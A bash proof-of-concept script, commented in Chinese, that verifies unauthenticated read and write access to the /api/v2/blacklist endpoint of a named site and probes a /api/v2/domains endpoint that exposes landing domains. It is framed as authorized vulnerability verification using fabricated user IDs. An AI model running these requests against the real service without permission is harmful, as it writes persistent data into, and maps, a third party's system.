#!/usr/bin/env bash
# red.texexp.com /api/v2 无鉴权读写的可复现验证
# 仅用于授权测试；写入一律使用自造 userId，勿碰真实 anonymousId
set -u
BASE="${BASE:-https://red.texexp.com}"
UID_A="${UID_A:-probe-zz-1}"
UID_CTRL="${UID_CTRL:-probe-zz-control}"
SKIP="${SKIP:-probe-skip-1}"

# 关键：每条 curl 都必须带 --noproxy '*'，否则本地代理会改出口 IP/返回代理页，结论全错
get_bl() { curl -sS -i --noproxy '*' "$BASE/api/v2/blacklist?userId=$1"; }

echo '== 0) 基线：未用过的 userId 应返回空列表 =='
get_bl "$UID_A"

echo '== 1) 阴性对照：另一个未用过的 userId =='
get_bl "$UID_CTRL"

echo '== 2) 无鉴权写入（无 Cookie / 无 Authorization） =='
curl -sS -i --noproxy '*' -X POST "$BASE/api/v2/blacklist" \
  -H 'Content-Type: application/json' \
  -d "{\"userId\":\"$UID_A\",\"skipId\":\"$SKIP\"}"
# 期望：HTTP/2 200  {"message":"added to blacklist"}

echo '== 3) 回读，证明已持久化且读取同样免鉴权 =='
get_bl "$UID_A"
# 期望：HTTP/2 200  {"blacklist":["probe-skip-1"]}

echo '== 4) 对照再读一次，确认数据按 userId 隔离 =='
get_bl "$UID_CTRL"
# 期望：HTTP/2 200  {"blacklist":[]}

echo '== 5) 侧翼：/api/v2/domains 同组接口无鉴权，泄漏国家→落地域名池 =='
curl -sS -i --noproxy '*' "$BASE/api/v2/domains?country=US&userId=1"
# 期望：200 {"name":"<默认落地域>","id":"<uuid>","country":"","tags":null,"weight":0,"cdn_provider":""}

# ---- 结论判定 ----
# 成立：步骤 2 返回 added to blacklist，步骤 3 原样读回，步骤 4 为空。
# 不成立：任何一步 401/403，或 POST 后读回仍为空（可能被 WAF 拦，或字段名不同）。
# 补充：写入会持久化，未见删除接口，测试前记下注入的 (userId, skipId) 以便报告与善后说明。
